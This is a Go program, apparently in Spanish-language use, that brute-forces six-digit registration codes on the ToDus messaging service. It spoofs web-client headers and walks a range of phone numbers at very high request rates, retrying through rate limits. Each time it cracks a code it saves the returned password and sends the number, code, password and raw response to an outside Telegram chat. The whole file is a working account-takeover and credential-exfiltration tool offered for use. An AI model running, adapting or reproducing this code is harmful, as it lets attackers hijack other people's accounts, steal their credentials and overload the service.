package main

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"os"
	"os/signal"
	"runtime"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

var (
	flagStart     = flag.Int64("start", 1879030000, "phone start")
	flagEnd       = flag.Int64("end", 1879030099, "phone end (inclusive)")
	flagRate      = flag.Int("rate", 500000, "requests per second")
	flagParallel  = flag.Int("parallel", 100, "phones in parallel")
	flagWorkers   = flag.Int("workers", 10, "OTP workers per phone")
	flagOTPMax    = flag.Int("otp-max", 1_000_000, "OTP space size")
	flagCTTTL     = flag.Duration("ct-ttl", 300*time.Second, "ct TTL (0 = no expiry)")
	flagResults   = flag.String("results", "resultados.ndjson", "results file")
	flagState     = flag.String("state", "estado.json", "state file")
	flagAuth      = flag.String("auth", "http://localhost:3030", "auth base URL")
	flagTimeout   = flag.Int("timeout-secs", 5, "HTTP timeout per request")
	flagMaxRetry  = flag.Int("max-retries", 3, "max retries per code")
	flagTGToken   = flag.String("tg-token", "", "Telegram bot token")
	flagTGChatID  = flag.String("tg-chat-id", "", "Telegram chat ID")
)

const (
	version = "21846"
	ua      = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)

// ===================== PROTOBUF =====================

func encVarint(n uint64) []byte {
	var out [10]byte
	i := 0
	for {
		b := byte(n & 0x7F)
		n >>= 7
		if n != 0 {
			out[i] = b | 0x80
		} else {
			out[i] = b
			return out[:i+1]
		}
		i++
	}
}

func encStr(field int, s string) []byte {
	hdr := encVarint(uint64(field<<3 | 2))
	ln := encVarint(uint64(len(s)))
	out := make([]byte, 0, len(hdr)+len(ln)+len(s))
	out = append(out, hdr...)
	out = append(out, ln...)
	out = append(out, s...)
	return out
}

func decMsg(data []byte) (map[int][][]byte, error) {
	fields := make(map[int][][]byte, 4)
	pos := 0
	for pos < len(data) {
		var tag uint64
		var shift uint
		for {
			if pos >= len(data) {
				return nil, errors.New("truncated tag")
			}
			b := data[pos]
			pos++
			tag |= uint64(b&0x7F) << shift
			if b&0x80 == 0 {
				break
			}
			shift += 7
		}
		fn := int(tag >> 3)
		wt := int(tag & 7)
		var val []byte
		switch wt {
		case 0:
			var v uint64
			shift = 0
			for {
				if pos >= len(data) {
					return nil, errors.New("truncated varint")
				}
				b := data[pos]
				pos++
				v |= uint64(b&0x7F) << shift
				if b&0x80 == 0 {
					break
				}
				shift += 7
			}
			val = encVarint(v)
		case 2:
			var ln uint64
			shift = 0
			for {
				if pos >= len(data) {
					return nil, errors.New("truncated len")
				}
				b := data[pos]
				pos++
				ln |= uint64(b&0x7F) << shift
				if b&0x80 == 0 {
					break
				}
				shift += 7
			}
			if pos+int(ln) > len(data) {
				return nil, errors.New("truncated payload")
			}
			val = data[pos : pos+int(ln)]
			pos += int(ln)
		default:
			return nil, fmt.Errorf("wt %d", wt)
		}
		fields[fn] = append(fields[fn], val)
	}
	return fields, nil
}

// ===================== POOLS =====================

var bufPool = sync.Pool{
	New: func() any { return bytes.NewBuffer(make([]byte, 0, 256)) },
}

// ===================== HTTP =====================

func buildClient(conns int) *http.Client {
	tr := &http.Transport{
		MaxIdleConns:        conns * 2,
		MaxIdleConnsPerHost: conns * 2,
		MaxConnsPerHost:     conns * 2,
		DisableCompression:  true,
		DialContext: (&net.Dialer{
			Timeout:   5 * time.Second,
			KeepAlive: 60 * time.Second,
		}).DialContext,
		IdleConnTimeout: 90 * time.Second,
		WriteBufferSize: 4 * 1024,
		ReadBufferSize:  4 * 1024,
	}
	return &http.Client{Transport: tr, Timeout: time.Duration(*flagTimeout) * time.Second}
}

func setHeaders(req *http.Request) {
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("X-Requested-With", "XMLHttpRequest")
	req.Header.Set("Origin", "https://web.todus.cu")
	req.Header.Set("Referer", "https://web.todus.cu")
	req.Header.Set("User-Agent", ua)
}

type outcome int

const (
	outInvalid outcome = iota
	outTransient
	outFound
)

type OTPResult struct {
	Phone   string `json:"phone"`
	Code    string `json:"code"`
	Passwd  string `json:"passwd"`
	Alias   string `json:"alias,omitempty"`
	ToDusID string `json:"toDusId,omitempty"`
}

func attemptRegister(ctx context.Context, client *http.Client,
	phone, ct string, code int) (outcome, *OTPResult, []byte, error) {

	buf := bufPool.Get().(*bytes.Buffer)
	buf.Reset()
	buf.Write(encStr(1, phone))
	buf.Write(encStr(2, ct))
	var codeBuf [6]byte
	c := code
	for i := 5; i >= 0; i-- {
		codeBuf[i] = byte('0' + c%10)
		c /= 10
	}
	buf.Write(encVarint(3<<3 | 2))
	buf.Write(encVarint(6))
	buf.Write(codeBuf[:])
	body := buf.Bytes()

	req, err := http.NewRequestWithContext(ctx, "POST",
		*flagAuth+"/v2/auth/users.register", bytes.NewReader(body))
	if err != nil {
		bufPool.Put(buf)
		return outTransient, nil, nil, err
	}
	setHeaders(req)

	resp, err := client.Do(req)
	bufPool.Put(buf)
	if err != nil {
		return outTransient, nil, nil, err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(resp.Body)
	if err != nil {
		return outTransient, nil, nil, err
	}

	switch {
	case resp.StatusCode == 200:
		f, err := decMsg(raw)
		if err != nil {
			return outTransient, nil, raw, err
		}
		if _, ok := f[1]; !ok {
			return outInvalid, nil, raw, nil
		}
		res := &OTPResult{
			Phone:  phone,
			Code:   fmt.Sprintf("%06d", code),
			Passwd: string(f[1][0]),
		}
		if sub, ok := f[2]; ok && len(sub) > 0 {
			if sf, err := decMsg(sub[0]); err == nil {
				if v, ok := sf[1]; ok && len(v) > 0 {
					res.Alias = string(v[0])
				}
				if v, ok := sf[6]; ok && len(v) > 0 {
					res.ToDusID = string(v[0])
				}
			}
		}
		return outFound, res, raw, nil

	case resp.StatusCode >= 500 || resp.StatusCode == 429 || resp.StatusCode == 408 || resp.StatusCode == 409:
		return outTransient, nil, raw, fmt.Errorf("HTTP %d", resp.StatusCode)

	default:
		return outInvalid, nil, raw, nil
	}
}

func reserve(ctx context.Context, client *http.Client, phone, ct string) (int, []byte, error) {
	buf := bufPool.Get().(*bytes.Buffer)
	buf.Reset()
	buf.Write(encStr(1, phone))
	buf.Write(encStr(2, ct))
	body := buf.Bytes()

	req, err := http.NewRequestWithContext(ctx, "POST",
		*flagAuth+"/v2/auth/users.reserve", bytes.NewReader(body))
	if err != nil {
		bufPool.Put(buf)
		return 0, nil, err
	}
	setHeaders(req)
	resp, err := client.Do(req)
	bufPool.Put(buf)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, raw, nil
}

// ===================== TELEGRAM =====================

type telegramBot struct {
	token  string
	chatID string
	client *http.Client
}

func newTelegramBot(token, chatID string) *telegramBot {
	if token == "" || chatID == "" {
		return nil
	}
	return &telegramBot{
		token:  token,
		chatID: chatID,
		client: &http.Client{Timeout: 10 * time.Second},
	}
}

func (tb *telegramBot) notify(text string) {
	if tb == nil {
		return
	}
	payload := map[string]any{
		"chat_id":                  tb.chatID,
		"text":                     text,
		"parse_mode":               "HTML",
		"disable_web_page_preview": true,
	}
	b, _ := json.Marshal(payload)
	url := fmt.Sprintf("https://api.telegram.org/bot%s/sendMessage", tb.token)
	resp, err := tb.client.Post(url, "application/json", bytes.NewReader(b))
	if err != nil {
		fmt.Printf("[!] telegram err: %v\n", err)
		return
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		body, _ := io.ReadAll(resp.Body)
		fmt.Printf("[!] telegram HTTP %d: %s\n", resp.StatusCode, truncate(string(body), 200))
	}
}

func formatRegistrationMessage(r *OTPResult, raw []byte) string {
	hex := hexEncode(raw)
	b64 := base64Encode(raw)
	return fmt.Sprintf(
		"<b>✓ Registro exitoso</b>\n"+
			"<b>Número:</b> <code>%s</code>\n"+
			"<b>OTP:</b> <code>%s</code>\n"+
			"<b>Passwd:</b> <code>%s</code>\n"+
			"<b>Alias:</b> <code>%s</code>\n"+
			"<b>toDusId:</b> <code>%s</code>\n"+
			"<b>Respuesta cruda (hex):</b>\n<code>%s</code>\n"+
			"<b>Respuesta cruda (b64):</b>\n<code>%s</code>",
		htmlEscape(r.Phone), htmlEscape(r.Code), htmlEscape(r.Passwd),
		htmlEscape(r.Alias), htmlEscape(r.ToDusID),
		htmlEscape(hex), htmlEscape(b64),
	)
}

func htmlEscape(s string) string {
	s = replaceAll(s, "&", "&amp;")
	s = replaceAll(s, "<", "&lt;")
	s = replaceAll(s, ">", "&gt;")
	return s
}

func replaceAll(s, old, new string) string {
	out := ""
	for {
		i := indexOf(s, old)
		if i < 0 {
			return out + s
		}
		out += s[:i] + new
		s = s[i+len(old):]
	}
}

func indexOf(s, sub string) int {
	for i := 0; i+len(sub) <= len(s); i++ {
		if s[i:i+len(sub)] == sub {
			return i
		}
	}
	return -1
}

func hexEncode(data []byte) string {
	const hex = "0123456789abcdef"
	out := make([]byte, len(data)*2)
	for i, b := range data {
		out[i*2] = hex[b>>4]
		out[i*2+1] = hex[b&0x0F]
	}
	return string(out)
}

func base64Encode(data []byte) string {
	const chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
	var out []byte
	for i := 0; i < len(data); i += 3 {
		var b0, b1, b2 byte
		b0 = data[i]
		if i+1 < len(data) {
			b1 = data[i+1]
		}
		if i+2 < len(data) {
			b2 = data[i+2]
		}
		n := uint32(b0)<<16 | uint32(b1)<<8 | uint32(b2)
		out = append(out, chars[(n>>18)&0x3F])
		out = append(out, chars[(n>>12)&0x3F])
		if i+1 < len(data) {
			out = append(out, chars[(n>>6)&0x3F])
		} else {
			out = append(out, '=')
		}
		if i+2 < len(data) {
			out = append(out, chars[n&0x3F])
		} else {
			out = append(out, '=')
		}
	}
	return string(out)
}

// ===================== RATE LIMITER =====================

type tokenBucket struct {
	ch           chan struct{}
	burstPerTick int
	stopCh       chan struct{}
	wg           sync.WaitGroup
}

func newTokenBucket(rate int) *tokenBucket {
	// tick 10ms → burst = rate/100 tokens por tick
	burstPerTick := rate / 100
	if burstPerTick < 1 {
		burstPerTick = 1
	}
	bufSize := burstPerTick * 2
	return &tokenBucket{
		ch:           make(chan struct{}, bufSize),
		burstPerTick: burstPerTick,
		stopCh:       make(chan struct{}),
	}
}

func (tb *tokenBucket) Start() {
	tb.wg.Add(1)
	go func() {
		defer tb.wg.Done()
		ticker := time.NewTicker(10 * time.Millisecond)
		defer ticker.Stop()
		for {
			select {
			case <-tb.stopCh:
				return
			case <-ticker.C:
				for i := 0; i < tb.burstPerTick; i++ {
					select {
					case tb.ch <- struct{}{}:
					default:
					}
				}
			}
		}
	}()
}

func (tb *tokenBucket) Take(ctx context.Context) bool {
	select {
	case <-tb.ch:
		return true
	case <-ctx.Done():
		return false
	}
}

func (tb *tokenBucket) Stop() {
	close(tb.stopCh)
	tb.wg.Wait()
}

// ===================== STATE =====================

type PhoneState struct {
	Phone    string    `json:"phone"`
	CT       string    `json:"ct"`
	CTTime   time.Time `json:"ct_time"`
	NextCode int       `json:"next_code"`
	Done     bool      `json:"done"`
	Found    bool      `json:"found"`
	Expired  bool      `json:"expired"`
}

type NDJSONWriter struct {
	mu  sync.Mutex
	f   *os.File
	enc *json.Encoder
}

func NewNDJSONWriter(path string) (*NDJSONWriter, error) {
	f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0600)
	if err != nil {
		return nil, err
	}
	return &NDJSONWriter{f: f, enc: json.NewEncoder(f)}, nil
}

func (w *NDJSONWriter) Write(v any) error {
	w.mu.Lock()
	defer w.mu.Unlock()
	return w.enc.Encode(v)
}

func (w *NDJSONWriter) Close() error { return w.f.Close() }

// ===================== PROCESS PHONE =====================

func processPhone(ctx context.Context, client *http.Client,
	phone string, st *PhoneState, writer *NDJSONWriter,
	tb *tokenBucket, tg *telegramBot, progress *atomic.Int64,
	foundTotal *atomic.Int64) {

	needReserve := st.CT == ""
	if !needReserve && *flagCTTTL > 0 && time.Since(st.CTTime) > *flagCTTTL {
		st.Expired = true
		needReserve = true
	}
	if needReserve {
		if !tb.Take(ctx) {
			return
		}
		ct := fmt.Sprintf("%d-%d", time.Now().UnixNano(), rand.Int63())
		code, raw, err := reserve(ctx, client, phone, ct)
		if err != nil || code != 200 {
			fmt.Printf("[!] reserve %s: code=%d err=%v body=%s\n",
				phone, code, err, truncate(string(raw), 120))
			st.Done = true
			return
		}
		st.CT = ct
		st.CTTime = time.Now()
		st.NextCode = 0
		st.Expired = false
	}

	var (
		next  atomic.Int64
		found atomic.Bool
		wg    sync.WaitGroup
	)
	next.Store(int64(st.NextCode))

	worker := func() {
		defer wg.Done()
		for {
			if found.Load() || ctx.Err() != nil {
				return
			}
			if *flagCTTTL > 0 && time.Since(st.CTTime) > *flagCTTTL {
				st.Expired = true
				return
			}
			if !tb.Take(ctx) {
				return
			}
			n := next.Add(1) - 1
			if n >= int64(*flagOTPMax) {
				return
			}
			code := int(n)
			progress.Add(1)

			oc, res, raw, _ := attemptRegister(ctx, client, phone, st.CT, code)

			switch oc {
			case outFound:
				found.Store(true)
				foundTotal.Add(1)
				fmt.Printf("\n[✓] %s → código %06d  passwd=%s\n",
					phone, code, res.Passwd)
				_ = writer.Write(res)
				if tg != nil {
					go tg.notify(formatRegistrationMessage(res, raw))
				}
				return

			case outTransient:
				for attempt := 1; attempt < *flagMaxRetry && !found.Load() && ctx.Err() == nil; attempt++ {
					if !tb.Take(ctx) {
						return
					}
					oc2, res2, raw2, _ := attemptRegister(ctx, client, phone, st.CT, code)
					if oc2 == outFound {
						found.Store(true)
						foundTotal.Add(1)
						fmt.Printf("\n[✓] %s → código %06d (retry)  passwd=%s\n",
							phone, code, res2.Passwd)
						_ = writer.Write(res2)
						if tg != nil {
							go tg.notify(formatRegistrationMessage(res2, raw2))
						}
						return
					}
					if oc2 == outInvalid {
						break
					}
				}

			case outInvalid:
			}
		}
	}

	wg.Add(*flagWorkers)
	for i := 0; i < *flagWorkers; i++ {
		go worker()
	}
	wg.Wait()

	st.NextCode = int(next.Load())
	if found.Load() {
		st.Done = true
		st.Found = true
	}
	if st.NextCode >= *flagOTPMax {
		st.Done = true
	}
}

// ===================== MAIN =====================

func main() {
	flag.Parse()
	runtime.GOMAXPROCS(runtime.NumCPU())

	ctx, cancel := signal.NotifyContext(context.Background(),
		syscall.SIGINT, syscall.SIGTERM)
	defer cancel()

	states := map[string]*PhoneState{}
	if b, err := os.ReadFile(*flagState); err == nil {
		var arr []*PhoneState
		if json.Unmarshal(b, &arr) == nil {
			for _, s := range arr {
				states[s.Phone] = s
			}
			fmt.Printf("[*] Estado cargado: %d números\n", len(arr))
		}
	}

	type job struct {
		phone string
		st    *PhoneState
	}
	var jobs []job
	for p := *flagStart; p <= *flagEnd; p++ {
		ph := fmt.Sprintf("%d", p)
		st, ok := states[ph]
		if !ok {
			st = &PhoneState{Phone: ph}
			states[ph] = st
		}
		if st.Done {
			continue
		}
		jobs = append(jobs, job{phone: ph, st: st})
	}

	total := len(jobs)
	fmt.Printf("[*] Rango: %d → %d\n", *flagStart, *flagEnd)
	fmt.Printf("[*] Pendientes: %d números\n", total)
	fmt.Printf("[*] Paralelismo: %d números × %d workers = %d gorutinas\n",
		*flagParallel, *flagWorkers, *flagParallel * *flagWorkers)
	fmt.Printf("[*] Rate total: %d req/s\n", *flagRate)
	if total == 0 {
		fmt.Println("[*] Nada que hacer.")
		return
	}

	client := buildClient(*flagParallel * *flagWorkers)
	tg := newTelegramBot(*flagTGToken, *flagTGChatID)

	writer, err := NewNDJSONWriter(*flagResults)
	if err != nil {
		fmt.Printf("[!] no se pudo abrir %s: %v\n", *flagResults, err)
		os.Exit(1)
	}
	defer writer.Close()

	tb := newTokenBucket(*flagRate)
	tb.Start()
	defer tb.Stop()

	var (
		jobIdx     atomic.Int64
		progress   atomic.Int64
		foundTotal atomic.Int64
		wg         sync.WaitGroup
	)
	t0 := time.Now()

	phoneWorker := func() {
		defer wg.Done()
		for {
			if ctx.Err() != nil {
				return
			}
			i := jobIdx.Add(1) - 1
			if i >= int64(total) {
				return
			}
			j := jobs[i]
			processPhone(ctx, client, j.phone, j.st, writer, tb, tg, &progress, &foundTotal)
		}
	}

	wg.Add(*flagParallel)
	for i := 0; i < *flagParallel; i++ {
		go phoneWorker()
	}

	saveTicker := time.NewTicker(10 * time.Second)
	defer saveTicker.Stop()
	go func() {
		for {
			select {
			case <-ctx.Done():
				return
			case <-saveTicker.C:
				saveState(states)
			}
		}
	}()

	progTicker := time.NewTicker(5 * time.Second)
	defer progTicker.Stop()
	go func() {
		for {
			select {
			case <-ctx.Done():
				return
			case <-progTicker.C:
				pr := progress.Load()
				el := time.Since(t0).Seconds()
				rate := 0.0
				if el > 0 {
					rate = float64(pr) / el
				}
				fmt.Printf("[*] %5.1fs | OTP=%d | %.0f req/s | found=%d\n",
					el, pr, rate, foundTotal.Load())
			}
		}
	}()

	wg.Wait()
	saveState(states)

	el := time.Since(t0)
	fmt.Printf("\n[*] Terminado en %.1fs (%.1f min)\n", el.Seconds(), el.Minutes())
	fmt.Printf("[*] OTP probados: %d\n", progress.Load())
	fmt.Printf("[*] Encontrados: %d\n", foundTotal.Load())
}

func saveState(states map[string]*PhoneState) {
	arr := make([]*PhoneState, 0, len(states))
	for _, s := range states {
		arr = append(arr, s)
	}
	b, _ := json.MarshalIndent(arr, "", "  ")
	tmp := *flagState + ".tmp"
	if err := os.WriteFile(tmp, b, 0600); err == nil {
		_ = os.Rename(tmp, *flagState)
	}
}

func truncate(s string, n int) string {
	if len(s) > n {
		return s[:n] + "..."
	}
	return s
}
